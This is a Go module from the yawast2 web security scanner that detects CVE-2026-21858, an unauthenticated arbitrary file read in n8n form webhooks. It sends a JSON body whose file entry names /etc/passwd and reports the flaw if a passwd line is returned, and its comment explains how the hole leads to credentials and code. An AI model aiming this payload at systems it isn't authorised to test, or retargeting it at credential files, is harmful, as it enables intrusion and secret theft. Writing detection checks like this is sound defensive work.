package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(N8nForm{}) }

const ruleN8nForm = "app.n8n.cve-2026-21858"

// N8nForm checks n8n's form webhooks for CVE-2026-21858 ("Ni8mare", 1.65.0
// to 1.120.x): a form endpoint takes a JSON body's files as if they were
// uploads, without checking the Content-Type, so a file entry's filepath
// names any file on the server for the workflow to receive, without
// credentials: its database and config (credentials, the encryption key),
// then code.
//
// On the n8n forms the scan reached (their id='n8n-form'), it posts a JSON
// body whose file entry names /etc/passwd: a passwd line in the answer is
// the finding. That shows where the workflow sends its upload back (as
// form workflows that return the document do); elsewhere the file is read
// unseen, and nothing is reported. Validated on 1.65.0 and 1.121.0 in
// test/labs/n8n.
type N8nForm struct{}

func (N8nForm) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.n8n-form",
		Name: "n8n form webhook arbitrary file read (CVE-2026-21858)",
		Description: "On the n8n forms the scan reached, posts a JSON body whose file entry names /etc/passwd: the file " +
			"in the answer means any file can be read. Shown where the workflow returns its upload.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "n8n", "node", "disclosure"},
		Rules:         []string{ruleN8nForm},
	}
}

func (N8nForm) Run(ctx context.Context, env *engine.Env) error {
	seen := map[string]bool{}
	for _, ex := range pages(env) {
		u := ex.Request.URL
		if len(seen) >= 3 || seen[u.Path] || !bytes.Contains(ex.Body, []byte("id='n8n-form'")) {
			continue
		}
		seen[u.Path] = true
		body, _ := json.Marshal(map[string]any{"data": map[string]any{}, "files": map[string]any{
			"file1": map[string]any{"filepath": "/etc/passwd", "originalFilename": "yawast.bin",
				"mimetype": "application/octet-stream", "size": 10}}})
		form := *u
		form.RawQuery, form.Fragment = "", ""
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, form.String(), bytes.NewReader(body))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/json")
		rx, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		m := passwdLine.Find(rx.Body)
		if m == nil {
			continue
		}
		ev := rx.Evidence()
		ev.Payload = string(body)
		ev.Highlight = string(m)
		ev.Data = map[string]string{"shown": "the form took the JSON body's file entry as an upload of /etc/passwd, " +
			"which the workflow sent back"}
		env.Emit(finding.Finding{RuleID: ruleN8nForm, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: form.String(), Method: http.MethodPost, Parameter: "files", ParameterIn: "body"},
			Evidence: ev})
		return nil
	}
	return nil
}
